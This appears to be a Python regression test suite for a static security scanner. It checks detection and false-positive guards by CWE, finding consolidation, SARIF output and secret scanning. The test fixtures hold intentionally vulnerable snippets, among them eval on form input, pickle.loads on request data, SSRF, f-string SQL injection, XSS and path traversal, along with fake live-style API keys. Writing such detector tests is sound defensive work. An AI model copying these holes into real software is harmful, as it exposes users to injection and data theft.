"""Regression suite for enterprise CWE coverage, 0-FP guards, dedup/consolidation parity, and secret scanning."""
from __future__ import annotations

import gc
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from ast_scanner import TaintTracker  # noqa: E402
from cli import consolidate_findings  # noqa: E402
from sarif_adapter import to_sarif  # noqa: E402
from secret_scanner import scan_text  # noqa: E402
from tcs_cli import execute_tcs_scan  # noqa: E402


def _cwes_in_tracker(code: str, filename: str = "snippet.py") -> set[str]:
    tracker = TaintTracker(files={filename: code})
    _, sinks, edges = tracker.analyze()
    sinks_by_id = {s.id: s for s in sinks}
    cwes: set[str] = set()
    for edge in edges:
        sink = sinks_by_id.get(edge.target_id)
        if sink and sink.metadata.get("cwe"):
            cwes.add(sink.metadata["cwe"])
        elif edge.proof_graph and getattr(edge.proof_graph, "cwe", None):
            cwes.add(edge.proof_graph.cwe)
    for sink in sinks:
        if sink.metadata.get("cwe") and sink.metadata.get("direct_sink"):
            cwes.add(sink.metadata["cwe"])
    return cwes


class TestEnterprisePositiveAndNegativeCWEs(unittest.TestCase):
    """Positive detections and 0-FP invariants for CWE-918, CWE-915, CWE-942, CWE-79, and Py3.16 syntax."""

    def test_cwe918_bool_or_ssrf_positive_and_safe(self):
        vuln = (
            "from flask import Flask, request\n"
            "import requests\n"
            "app = Flask(__name__)\n"
            "@app.post('/fetch')\n"
            "def fetch():\n"
            "    payload = request.get_json() or {}\n"
            "    url = payload.get('url')\n"
            "    return requests.get(url, timeout=5).text\n"
        )
        safe = (
            "import requests\n"
            "def fetch_static():\n"
            "    cfg = {'url': 'https://api.example.com/status'} or {}\n"
            "    return requests.get(cfg['url'], timeout=5).text\n"
        )
        self.assertIn("CWE-918", _cwes_in_tracker(vuln, "ssrf_pos.py"))
        self.assertNotIn("CWE-918", _cwes_in_tracker(safe, "ssrf_neg.py"))

    def test_cwe915_setattr_positive_and_safe(self):
        vuln = (
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "class User: pass\n"
            "@app.post('/profile')\n"
            "def update_profile():\n"
            "    u = User()\n"
            "    data = request.get_json()\n"
            "    for k, v in data.items():\n"
            "        setattr(u, k, v)\n"
            "    return 'ok'\n"
        )
        safe_const_attr = (
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "class User: pass\n"
            "@app.post('/profile')\n"
            "def update_name():\n"
            "    u = User()\n"
            "    setattr(u, 'display_name', request.form.get('name'))\n"
            "    return 'ok'\n"
        )
        self.assertIn("CWE-915", _cwes_in_tracker(vuln, "mass_pos.py"))
        self.assertNotIn("CWE-915", _cwes_in_tracker(safe_const_attr, "mass_neg.py"))

    def test_cwe942_cors_wildcard_with_credentials_positive_and_safe(self):
        vuln = (
            "from flask import Flask, make_response\n"
            "app = Flask(__name__)\n"
            "@app.after_request\n"
            "def add_cors(resp):\n"
            "    resp.headers['Access-Control-Allow-Origin'] = '*'\n"
            "    resp.headers['Access-Control-Allow-Credentials'] = 'true'\n"
            "    return resp\n"
        )
        safe_no_creds = (
            "from flask import Flask\n"
            "app = Flask(__name__)\n"
            "@app.after_request\n"
            "def add_public_cors(resp):\n"
            "    resp.headers['Access-Control-Allow-Origin'] = '*'\n"
            "    return resp\n"
        )
        safe_explicit_origin = (
            "from flask import Flask\n"
            "app = Flask(__name__)\n"
            "@app.after_request\n"
            "def add_strict_cors(resp):\n"
            "    resp.headers['Access-Control-Allow-Origin'] = 'https://app.example.com'\n"
            "    resp.headers['Access-Control-Allow-Credentials'] = 'true'\n"
            "    return resp\n"
        )
        self.assertIn("CWE-942", _cwes_in_tracker(vuln, "cors_pos.py"))
        self.assertNotIn("CWE-942", _cwes_in_tracker(safe_no_creds, "cors_neg1.py"))
        self.assertNotIn("CWE-942", _cwes_in_tracker(safe_explicit_origin, "cors_neg2.py"))

    def test_cwe79_flask_tuple_response_positive_and_safe(self):
        vuln = (
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/err')\n"
            "def err():\n"
            "    v = request.args.get('msg')\n"
            "    return f'<div>{v}</div>', 500\n"
        )
        safe_escaped = (
            "import html\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/err')\n"
            "def err_safe():\n"
            "    v = request.args.get('msg', '')\n"
            "    safe_v = html.escape(v)\n"
            "    return f'<div>{safe_v}</div>', 500\n"
        )
        safe_static = (
            "from flask import Flask\n"
            "app = Flask(__name__)\n"
            "@app.get('/ok')\n"
            "def ok_static():\n"
            "    return '<div>Static OK</div>', 500\n"
        )
        self.assertIn("CWE-79", _cwes_in_tracker(vuln, "xss_tuple_pos.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(safe_escaped, "xss_tuple_neg1.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(safe_static, "xss_tuple_neg2.py"))

    def test_py316_lazy_import_and_unparenthesized_except_tuple(self):
        vuln = (
            "lazy import json\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.post('/run')\n"
            "def run():\n"
            "    try:\n"
            "        expr = request.form.get('expr')\n"
            "        return str(eval(expr))\n"
            "    except ValueError, KeyError as exc:\n"
            "        return 'bad input', 400\n"
        )
        safe = (
            "lazy import json\n"
            "def parse_payload(raw: str):\n"
            "    try:\n"
            "        return json.loads(raw)\n"
            "    except ValueError, TypeError as exc:\n"
            "        return {'error': 'invalid'}\n"
        )
        self.assertIn("CWE-95", _cwes_in_tracker(vuln, "py316_pos.py"))
        self.assertEqual(set(), _cwes_in_tracker(safe, "py316_neg.py"))


class TestDedupConsolidationAndIdsParity(unittest.TestCase):
    """Verify same-site dedup, CWE-family consolidation, and sequential ID parity across app.py, cli.py, and tcs_cli.py."""

    def test_cli_consolidate_findings_families(self):
        raw = [
            {"file": "a.py", "line": 4, "cwe": "CWE-328", "severity": "HIGH", "confidence": "HIGH", "category": "WEAK_CRYPTO", "message": "CWE-328: sha1"},
            {"file": "a.py", "line": 4, "cwe": "CWE-327", "severity": "HIGH", "confidence": "HIGH", "category": "WEAK_CRYPTO", "message": "CWE-327: md5/sha1"},
            {"file": "a.py", "line": 8, "cwe": "CWE-614", "severity": "MEDIUM", "confidence": "HIGH", "category": "COOKIE", "message": "CWE-614: set_cookie"},
            {"file": "a.py", "line": 8, "cwe": "CWE-1004", "severity": "MEDIUM", "confidence": "HIGH", "category": "COOKIE", "message": "CWE-1004: set_cookie"},
            {"file": "a.py", "line": 8, "cwe": "CWE-1275", "severity": "LOW", "confidence": "HIGH", "category": "COOKIE", "message": "CWE-1275: set_cookie"},
            {"file": "a.py", "line": 12, "cwe": "CWE-400", "severity": "HIGH", "confidence": "MEDIUM", "category": "DOS", "message": "CWE-400: read"},
            {"file": "a.py", "line": 12, "cwe": "CWE-770", "severity": "HIGH", "confidence": "HIGH", "category": "DOS", "message": "CWE-770: read"},
        ]
        out = consolidate_findings(raw)
        cwes = [(f["line"], f["cwe"]) for f in out]
        self.assertEqual(cwes, [(4, "CWE-327"), (8, "CWE-614"), (12, "CWE-770")])

    def test_tcs_cli_and_app_parity_dedup_ids_and_sarif(self):
        try:
            from app import execute_tcs_ast_scan  # noqa: E402
        except ImportError:
            self.skipTest("app.py optional deps missing")

        stripe_tok = "sk_live_" + "51H8xYz9AbCdEfGhIjKlMnOpQr"
        code = (
            "import hashlib, pickle\n"
            "from flask import Flask, request, make_response\n"
            f'STRIPE_LIVE_SECRET = "{stripe_tok}"\n'
            "def endpoint():\n"
            "    h = hashlib.sha1(b'x').hexdigest()\n"
            "    p = pickle.loads(request.data)\n"
            "    resp = make_response('ok')\n"
            "    resp.set_cookie('sid', 'val', secure=False, httponly=False, samesite='None')\n"
            "    return resp\n"
        )
        cli_res = execute_tcs_scan({"app_sample.py": code}, audit_all=True, secrets=True)
        app_res = execute_tcs_ast_scan({"app_sample.py": code}, audit_all=True)

        cli_findings = cli_res["findings"]
        app_findings = app_res["findings"]

        cli_vuln_ids = [f["id"] for f in cli_findings if not f.get("is_secret")]
        cli_sec_ids = [f["id"] for f in cli_findings if f.get("is_secret")]
        app_vuln_ids = [f["id"] for f in app_findings if not f.get("is_secret")]
        app_sec_ids = [f["id"] for f in app_findings if f.get("is_secret")]

        self.assertEqual(cli_vuln_ids, [f"TimeCodeSecurity-VULN-{i:03d}" for i in range(1, len(cli_vuln_ids) + 1)])
        self.assertEqual(cli_sec_ids, [f"TimeCodeSecurity-SEC-{i:03d}" for i in range(1, len(cli_sec_ids) + 1)])
        self.assertEqual(app_vuln_ids, [f"TimeCodeSecurity-VULN-{i:03d}" for i in range(1, len(app_vuln_ids) + 1)])
        self.assertEqual(app_sec_ids, [f"TimeCodeSecurity-SEC-{i:03d}" for i in range(1, len(app_sec_ids) + 1)])

        # Same-site CWE set & cookie consolidation parity
        cli_sites = {(f["line_number"], f["cwe"]) for f in cli_findings}
        app_sites = {(f["line_number"], f["cwe"]) for f in app_findings}
        self.assertEqual(cli_sites, app_sites)
        cookie_rows = [f for f in cli_findings if f["cwe"] == "CWE-614"]
        self.assertEqual(len(cookie_rows), 1)
        self.assertIn("CWE-1004@8", cookie_rows[0].get("consolidated_from", []))
        self.assertIn("CWE-1275@8", cookie_rows[0].get("consolidated_from", []))

        # SARIF 2.1.0 conversion stays intact
        sarif = to_sarif(cli_res)
        self.assertEqual(sarif.get("version"), "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["results"]), len(cli_findings))


    def test_universal_arena_dedup_across_cwe_paths_and_sarif(self):
        from sarif_adapter import bound_sarif_document
        raw = [
            {"file": "./src/app.py", "line": 20, "cwe": "CWE-89", "severity": "HIGH", "confidence": "MEDIUM", "category": "SQLI", "message": "CWE-89: ast"},
            {"file": "src\\app.py", "line": 20, "cwe": "CWE-89", "severity": "CRITICAL", "confidence": "HIGH", "category": "SQLI", "message": "CWE-89: cross", "flow_trace": ["a -> b"]},
            {"file": "src/app.py", "line": 20, "cwe": "CWE-89", "severity": "HIGH", "confidence": "HIGH", "category": "SQLI", "message": "CWE-89: dup"},
            {"file": "src/app.py", "line": 17, "cwe": "CWE-489", "severity": "HIGH", "confidence": "HIGH", "category": "DEBUG", "message": "CWE-489: debug"},
            {"file": "src/app.py", "line": 17, "cwe": "CWE-668", "severity": "HIGH", "confidence": "HIGH", "category": "BIND", "message": "CWE-668: bind"},
        ]
        out = consolidate_findings(raw)
        self.assertEqual(len(out), 3)
        sqli = [f for f in out if f["cwe"] == "CWE-89"][0]
        self.assertEqual(sqli["file"], "src/app.py")
        self.assertEqual(sqli["severity"], "CRITICAL")
        self.assertEqual(sqli["flow_trace"], ["a -> b"])
        sarif_in = {"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "TCS", "rules": []}}, "results": [
            {"ruleId": "CWE-89", "level": "warning", "locations": [{"physicalLocation": {"artifactLocation": {"uri": "./src/app.py"}, "region": {"startLine": 20}}}]},
            {"ruleId": "CWE-89", "level": "error", "locations": [{"physicalLocation": {"artifactLocation": {"uri": "src/app.py"}, "region": {"startLine": 20}}}]},
        ]}]}
        sarif_out = bound_sarif_document(sarif_in)
        self.assertEqual(len(sarif_out["runs"][0]["results"]), 1)
        self.assertEqual(sarif_out["runs"][0]["results"][0]["level"], "error")


class TestSecretScannerPythonAndConfigParity(unittest.TestCase):
    """Verify Python + config file secret detection and 0-FP guards."""

    def test_detects_real_secrets_across_python_and_config_files(self):
        aws_real = "wJalrXUtnFEMI/" + "K7MDENG/bPxRfiCYRealKey990"
        stripe_tok = "sk_live_" + "51H8xYz9AbCdEfGhIjKlMnOpQr"
        aes_bytes = 'b"01234567' + '89abcdef"'

        for fname, text, expected_type in (
            ("prod.env", f"AWS_BACKUP_SECRET={aws_real}\n", "aws_secret_key"),
            ("cfg.yaml", f"aws_backup_secret: {aws_real}\n", "aws_secret_key"),
            ("cfg.ini", f"aws_backup_secret = {aws_real}\n", "aws_secret_key"),
            ("settings.py", f'AWS_BACKUP_SECRET = "{aws_real}"\n', "aws_secret_key"),
            ("keys.py", f"AES_STATIC_KEY = {aes_bytes}\n", "hardcoded_credential_variable"),
            ("pay.py", f'STRIPE_KEY = "{stripe_tok}"\n', "stripe_key"),
        ):
            findings = scan_text(text, fname)
            self.assertGreaterEqual(len(findings), 1, f"Expected finding for {fname}")
            self.assertEqual(findings[0].secret_type, expected_type, fname)

    def test_zero_fp_on_placeholders_env_pointers_and_zero_bytes(self):
        aws_example = "wJalrXUtnFEMI/" + "K7MDENG/bPxRfiCYEXAMPLEKEY"
        for fname, text in (
            ("prod.env", "AWS_BACKUP_SECRET=your_secret_here\n"),
            ("cfg.yaml", "aws_backup_secret: os.environ/AWS_BACKUP_SECRET\n"),
            ("cfg.yaml", "aws_backup_secret: ${AWS_BACKUP_SECRET}\n"),
            ("settings.py", 'secret_key = "/var/run/secrets/kubernetes/service/key1"\n'),
            ("prod.env", "secret_key=/var/run/secrets/kubernetes/service/key1\n"),
            ("settings.py", 'AWS_BACKUP_SECRET = "your_secret_here_your_secret_here_123456"\n'),
            ("settings.py", 'AWS_BACKUP_SECRET_ENV_NAME = "PROD_AWS_BACKUP_SECRET"\n'),
            ("keys.py", 'AES_STATIC_KEY = b"0000000000000000"\n'),
            ("keys.py", 'AES_STATIC_KEY = "0000000000000000"\n'),
        ):
            self.assertEqual(scan_text(text, fname), [], (fname, text))


class TestHomeAssistantFalsePositiveReductions(unittest.TestCase):
    """Verify the 5 surgical HA FP fixes suppress FPs while preserving all TPs."""

    @staticmethod
    def _analyze_edges(code: str, filename: str = "ha_mod.py"):
        tracker = TaintTracker(files={filename: code}, audit_all=True)
        _, sinks, edges = tracker.analyze()
        sinks_by_id = {s.id: s for s in sinks}
        out = []
        for edge in edges:
            sink = sinks_by_id.get(edge.target_id)
            if sink:
                out.append((sink.metadata.get("cwe"), edge.kind, edge.confidence, sink.symbol))
        return out

    def test_cwe117_http_taint_high_vs_debug_or_non_http_downgraded(self):
        from cli import _apply_clean_default, _findings_for

        http_info = (
            "import logging\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/u')\n"
            "def show():\n"
            "    user = request.args.get('u')\n"
            "    logging.info('User login: %s', user)\n"
        )
        internal_debug = (
            "import logging\n"
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.post('/webhook')\n"
            "def webhook():\n"
            "    payload = request.args.get('ev')\n"
            "    logging.debug('Webhook debug: %s', payload)\n"
        )
        crud_no_http = (
            "import logging\n"
            "def sync_entity(dag_id):\n"
            "    logging.info('Syncing %s', dag_id)\n"
        )
        # Positive: proven HTTP taint on info() stays CONFIRMED / HIGH and survives clean-default
        pos_tracker = TaintTracker(files={"routes.py": http_info}, audit_all=True)
        _, _, pos_edges = pos_tracker.analyze()
        pos_findings = _findings_for(pos_tracker, pos_edges)
        kept_pos, _ = _apply_clean_default(pos_findings)
        self.assertTrue(any(f["cwe"] == "CWE-117" and f["confidence"] == "HIGH" for f in kept_pos))

        # Negative (clean-default holds back debug / non-HTTP pattern-only logs)
        for fname, snippet in (("routes.py", internal_debug), ("api/sync.py", crud_no_http)):
            t = TaintTracker(files={fname: snippet}, audit_all=True)
            _, _, edges = t.analyze()
            c117_edges = [e for e in edges if e.kind == "CONFIRMED_DATA_FLOW"]
            self.assertEqual(c117_edges, [], fname)
            kept, _ = _apply_clean_default(_findings_for(t, edges))
            self.assertEqual([f for f in kept if f["cwe"] == "CWE-117"], [], fname)

    def test_cwe532_high_risk_secrets_only_and_exclude_bool_len_masked_pin(self):
        tp_code = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def auth_fail(password, access_token):\n"
            "    logger.warning('bad password=%s', password)\n"
            "    logger.info('tok=%s', access_token)\n"
        )
        fp_code = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def hw_status(pin, token, access_token, secret, api_key):\n"
            "    masked_pw = '***'\n"
            "    logger.info('GPIO pin=%s token=%s', pin, token)\n"
            "    logger.info('has=%s len=%d', bool(access_token), len(secret))\n"
            "    logger.debug('redacted=%s mask=%s', async_redact_data(api_key), masked_pw)\n"
            "    logger.info('set=%s none=%s', secret is not None, 'y' if secret else 'n')\n"
        )
        self.assertIn("CWE-532", _cwes_in_tracker(tp_code, "cwe532_tp.py"))
        self.assertNotIn("CWE-532", _cwes_in_tracker(fp_code, "cwe532_fp.py"))

    def test_cwe89_sqlalchemy_text_ddl_metadata_suppressed_dml_or_tainted_kept(self):
        tp_select = (
            "from sqlalchemy import text\n"
            "def q(session, uid):\n"
            "    return session.execute(text(f'SELECT * FROM users WHERE id = {uid}'))\n"
        )
        tp_tainted_ddl = (
            "from flask import request\n"
            "from sqlalchemy import text\n"
            "def drop_t(session):\n"
            "    tbl = request.args.get('tbl')\n"
            "    return session.execute(text(f'DROP TABLE {tbl}'))\n"
        )
        fp_ddl_migrations = (
            "from sqlalchemy import text\n"
            "def migrate(conn, table_name, col_type):\n"
            "    conn.execute(text(f'ALTER TABLE {table_name} ADD COLUMN x {col_type}'))\n"
            "    conn.execute(text(f'CREATE TABLE {table_name} (id INT)'))\n"
            "    conn.execute(text(f'DROP TABLE IF EXISTS {table_name}'))\n"
            "    conn.execute(text(f'PRAGMA table_info({table_name})'))\n"
            "    conn.execute(text(f\"SELECT name FROM sqlite_master WHERE name='{table_name}'\"))\n"
        )
        self.assertIn("CWE-89", _cwes_in_tracker(tp_select, "sqli_tp1.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_tainted_ddl, "sqli_tp2.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_ddl_migrations, "ha_migrate.py"))

    def test_cwe862_home_assistant_view_and_requires_auth(self):
        tp_plain_django = (
            "from django.views import View\n"
            "class OrderView(View):\n"
            "    def get(self, request, pk):\n"
            "        return Order.objects.get(pk=pk)\n"
        )
        tp_ha_opt_out = (
            "class PublicHAView(HomeAssistantView):\n"
            "    requires_auth = False\n"
            "    def get(self, request, item_id):\n"
            "        return Item.objects.get(pk=item_id)\n"
        )
        fp_ha_default_auth = (
            "class ConfigEntryView(HomeAssistantView):\n"
            "    def get(self, request, item_id):\n"
            "        return Item.objects.get(pk=item_id)\n"
        )
        fp_explicit_requires_auth = (
            "from django.views import View\n"
            "class GuardedView(View):\n"
            "    requires_auth = True\n"
            "    def get(self, request, item_id):\n"
            "        return Item.objects.get(pk=item_id)\n"
        )
        self.assertIn("CWE-862", _cwes_in_tracker(tp_plain_django, "views_tp1.py"))
        self.assertIn("CWE-862", _cwes_in_tracker(tp_ha_opt_out, "views_tp2.py"))
        self.assertNotIn("CWE-862", _cwes_in_tracker(fp_ha_default_auth, "views_fp1.py"))
        self.assertNotIn("CWE-862", _cwes_in_tracker(fp_explicit_requires_auth, "views_fp2.py"))

    def test_cwe79_dynamic_html_argument_requires_web_context_or_http_taint(self):
        tp_django = (
            "from django.http import HttpResponse\n"
            "def greet(request, user_name):\n"
            "    return HttpResponse(f'<div>{user_name}</div>')\n"
        )
        tp_flask_http = (
            "from flask import request\n"
            "def send_card():\n"
            "    msg = request.args.get('msg')\n"
            "    return emit_html(f'<b>{msg}</b>')\n"
        )
        fp_hardware_messaging = (
            "def notify_devices(knx_client, webex, maxcube, state, room_id):\n"
            "    knx_client.send_telegram(f'<value>{state}</value>')\n"
            "    webex.messages.create(roomId=room_id, markdown=f'<b>{state}</b>')\n"
            "    maxcube.update_room(f'<span>{state}</span>')\n"
        )
        self.assertIn("CWE-79", _cwes_in_tracker(tp_django, "xss_tp1.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_flask_http, "xss_tp2.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_hardware_messaging, "knx_webex_fp.py"))


class TestUniversal6FalsePositiveClusters(unittest.TestCase):
    """Positive detections and 0-FP guards for the 6 universal FP clusters across real-world repos."""

    def test_1_cwe22_webbrowser_open_excluded_but_file_open_preserved(self):
        fp_webbrowser = (
            "import webbrowser\n"
            "from flask import request\n"
            "def launch():\n"
            "    url = request.args.get('url')\n"
            "    webbrowser.open(url)\n"
            "    webbrowser.open_new(url)\n"
            "    webbrowser.open_new_tab(url)\n"
        )
        tp_file_open = (
            "from pathlib import Path\n"
            "from flask import request\n"
            "def read_user_file():\n"
            "    p = request.args.get('p')\n"
            "    with open(p, 'r') as fh:\n"
            "        return fh.read()\n"
        )
        tp_path_open = (
            "from pathlib import Path\n"
            "from flask import request\n"
            "def read_path_file():\n"
            "    p = request.args.get('p')\n"
            "    po = Path(p)\n"
            "    return po.open('r').read()\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_webbrowser, "chainlit_server.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_file_open, "open_tp.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_path_open, "path_open_tp.py"))

    def test_2_cwe79_bare_response_requires_web_framework_context(self):
        fp_non_web_response = (
            "from dataclasses import dataclass\n"
            "@dataclass\n"
            "class Response:\n"
            "    prompt: object\n"
            "def ask(user_text):\n"
            "    return Response(Prompt(f'<b>{user_text}</b>'))\n"
        )
        tp_flask_response = (
            "from flask import Response, request\n"
            "def endpoint():\n"
            "    user = request.args.get('u')\n"
            "    return Response(f'<b>{user}</b>')\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_non_web_response, "llm_models.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_flask_response, "flask_resp_tp.py"))

    def test_3_cwe798_error_constants_and_prose_suppressed_real_secrets_kept(self):
        fp_constants = (
            "ACCESS_TOKEN_MISSING = 'Access token missing in the response'\n"
            "INVALID_API_KEY_ERR = 'Invalid API key provided'\n"
            "AUTH_HELP = 'Provide your bearer token in header'\n"
            "ERR_TXT = 'Invalid token provided by upstream server'\n"
        )
        tp_secret_direct = "PASSWORD = 'hunter2secret'\n"
        tp_secret_phrase = "PASSWORD_MESSAGE = 'the password is hunter2secret'\n"

        self.assertNotIn("CWE-798", _cwes_in_tracker(fp_constants, "err_const_fp.py"))
        self.assertEqual([], scan_text(fp_constants, "err_const_fp.py"))
        self.assertIn("CWE-798", _cwes_in_tracker(tp_secret_direct, "sec_tp1.py"))
        self.assertTrue(len(scan_text(tp_secret_direct, "sec_tp1.py")) >= 1)
        self.assertIn("CWE-798", _cwes_in_tracker(tp_secret_phrase, "sec_tp2.py"))
        self.assertTrue(len(scan_text(tp_secret_phrase, "sec_tp2.py")) >= 1)

    def test_4_cwe89_sqlalchemy_text_bound_parameters_safe_vs_concat_vuln(self):
        fp_bound = (
            "from sqlalchemy import text\n"
            "def run_query(session, query, parameters):\n"
            "    parameterized_query = text(query)\n"
            "    return session.execute(parameterized_query, parameters)\n"
        )
        fp_bound_kw = (
            "from sqlalchemy import text\n"
            "def run_query_kw(session, query, parameters):\n"
            "    return session.execute(text(query), params=parameters)\n"
        )
        tp_fstring_text = (
            "from sqlalchemy import text\n"
            "def run_vuln(session, uid, parameters):\n"
            "    return session.execute(text(f'SELECT * FROM t WHERE id={uid}'), parameters)\n"
        )
        tp_unbound_text = (
            "from sqlalchemy import text\n"
            "def run_unbound(session, query):\n"
            "    return session.execute(text(query))\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_bound, "sql_bound_fp.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_bound_kw, "sql_bound_kw_fp.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_fstring_text, "sql_fstring_tp.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_unbound_text, "sql_unbound_tp.py"))

    def test_5_cwe22_fixed_filename_path_and_listdir_safe_vs_http_tainted(self):
        fp_fixed_and_listdir = (
            "import os\n"
            "from pathlib import Path\n"
            "def load_aliases(user_dir):\n"
            "    path = user_dir() / 'aliases.json'\n"
            "    return path.read_text()\n"
            "def load_plugins(config_dir):\n"
            "    for file in os.listdir(config_dir):\n"
            "        with open(os.path.join(config_dir, file)) as fh:\n"
            "            fh.read()\n"
        )
        tp_tainted_path = (
            "import os\n"
            "from flask import request\n"
            "def download(user_dir):\n"
            "    path = user_dir() / request.args.get('f')\n"
            "    return path.read_text()\n"
        )
        tp_tainted_open = (
            "import os\n"
            "from flask import request\n"
            "def read_upload(UPLOAD_DIR):\n"
            "    return open(os.path.join(UPLOAD_DIR, request.args.get('f'))).read()\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_fixed_and_listdir, "llm_cli_fp.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_tainted_path, "path_tp.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_tainted_open, "open_join_tp.py"))

    def test_6_cwe117_clean_default_and_cwe400_cache_wrapper_vs_network_stream(self):
        from cli import _apply_clean_default, _findings_for

        fp_cache_read = (
            "def get_cached(raw_cache, key):\n"
            "    value = raw_cache.get(key)\n"
            "    if value is not None:\n"
            "        return value.read()\n"
        )
        tp_http_stream_read = (
            "from flask import request\n"
            "def read_body():\n"
            "    return request.stream.read()\n"
        )
        tp_sock_read = (
            "import socket\n"
            "def read_sock(sock):\n"
            "    fh = sock.makefile('r')\n"
            "    return fh.read()\n"
        )
        self.assertNotIn("CWE-400", _cwes_in_tracker(fp_cache_read, "cache_disk_fp.py"))
        self.assertIn("CWE-400", _cwes_in_tracker(tp_http_stream_read, "http_stream_tp.py"))
        self.assertIn("CWE-400", _cwes_in_tracker(tp_sock_read, "sock_read_tp.py"))

        fp_internal_log = (
            "def update_state(logger, val):\n"
            "    logger.logger.info('state %s', val)\n"
        )
        # Clean-default (a770668, cli.py:1938) holds back CWE-117 in INTERNAL_NON_WEB helpers;
        # decorate login_view as a real HTTP route so exposure is EXPOSED_PUBLIC_ROUTE.
        tp_http_log = (
            "from flask import Flask, request\n"
            "app = Flask(__name__)\n"
            "@app.get('/login')\n"
            "def login_view(logger):\n"
            "    u = request.args.get('u')\n"
            "    logger.logger.info('u=%s', u)\n"
        )
        fp_tracker = TaintTracker(files={"internal_log.py": fp_internal_log})
        _, _, fp_edges = fp_tracker.analyze()
        fp_findings = _findings_for(fp_tracker, fp_edges)
        kept_fp, _ = _apply_clean_default(
            [f for f in fp_findings if f.get("cwe") == "CWE-117"],
        )
        self.assertEqual([], kept_fp)

        tp_tracker = TaintTracker(files={"http_log.py": tp_http_log})
        _, _, tp_edges = tp_tracker.analyze()
        tp_findings = _findings_for(tp_tracker, tp_edges)
        kept_tp, _ = _apply_clean_default(
            [f for f in tp_findings if f.get("cwe") == "CWE-117"],
        )
        self.assertTrue(len(kept_tp) >= 1)


class TestRealWorld6RemainingFPReductions(unittest.TestCase):
    """Positive detections and 0-FP guards for Chainlit, Instructor, SQLModel, and simonw/llm."""

    def test_1_cwe918_self_attr_oauth_url_suppressed_but_untrusted_kept(self):
        fp_oauth_env = (
            "import os\n"
            "import httpx\n"
            "class OAuthProvider:\n"
            "    def __init__(self):\n"
            "        self.token_url = os.environ.get('TOKEN_URL', 'https://oauth.example.com/token')\n"
            "    async def get_token(self, payload):\n"
            "        async with httpx.AsyncClient() as client:\n"
            "            return await client.post(self.token_url, data=payload)\n"
        )
        tp_param_url = (
            "from flask import request\n"
            "import httpx\n"
            "async def proxy_post(payload):\n"
            "    url = request.args.get('u')\n"
            "    async with httpx.AsyncClient() as client:\n"
            "        return await client.post(url, data=payload)\n"
        )
        tp_tainted_self_attr = (
            "from flask import request\n"
            "import requests\n"
            "class ProxyClient:\n"
            "    def fetch(self):\n"
            "        self.url = request.args.get('url')\n"
            "        return requests.post(self.url)\n"
        )
        self.assertNotIn("CWE-918", _cwes_in_tracker(fp_oauth_env, "oauth_providers.py"))
        self.assertIn("CWE-918", _cwes_in_tracker(tp_param_url, "ssrf_param.py"))
        self.assertIn("CWE-918", _cwes_in_tracker(tp_tainted_self_attr, "ssrf_self_tainted.py"))

    def test_2_cwe22_read_text_write_text_clean_default_vs_tainted(self):
        fp_config_paths = (
            "import os\n"
            "from pathlib import Path\n"
            "def load_cfg():\n"
            "    translation_lib_file_path = Path(os.environ.get('APP_ROOT', '.')) / 'tr.json'\n"
            "    return translation_lib_file_path.read_text(encoding='utf-8')\n"
            "def save_cfg(body: str):\n"
            "    path = Path(os.environ.get('APP_ROOT', '.')) / 'cfg.json'\n"
            "    path.write_text(body)\n"
        )
        tp_inline_path_read = (
            "from pathlib import Path\n"
            "from flask import request\n"
            "def read_user_doc():\n"
            "    untrusted_param = request.args.get('p')\n"
            "    return Path(untrusted_param).read_text()\n"
        )
        tp_open_param = (
            "from flask import request\n"
            "def read_file():\n"
            "    untrusted_param = request.args.get('p')\n"
            "    return open(untrusted_param, 'r').read()\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_config_paths, "chainlit_config.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_inline_path_read, "path_inline_tp.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_open_param, "open_param_tp.py"))

    def test_3_cwe117_logger_fstring_requires_untrusted_taint(self):
        fp_logger_fstring = (
            "import os\n"
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def init_config():\n"
            "    config_file = os.environ.get('CHAINLIT_CFG', 'config.toml')\n"
            "    logger.info(f'Created default config file at {config_file}')\n"
            "    logger.warning('Using config %s', config_file)\n"
        )
        tp_logger_fstring = (
            "from flask import request\n"
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def handle():\n"
            "    user = request.args.get('user')\n"
            "    logger.info(f'User login {user}')\n"
        )
        self.assertNotIn("CWE-117", _cwes_in_tracker(fp_logger_fstring, "config_log_fp.py"))
        self.assertIn("CWE-117", _cwes_in_tracker(tp_logger_fstring, "config_log_tp.py"))

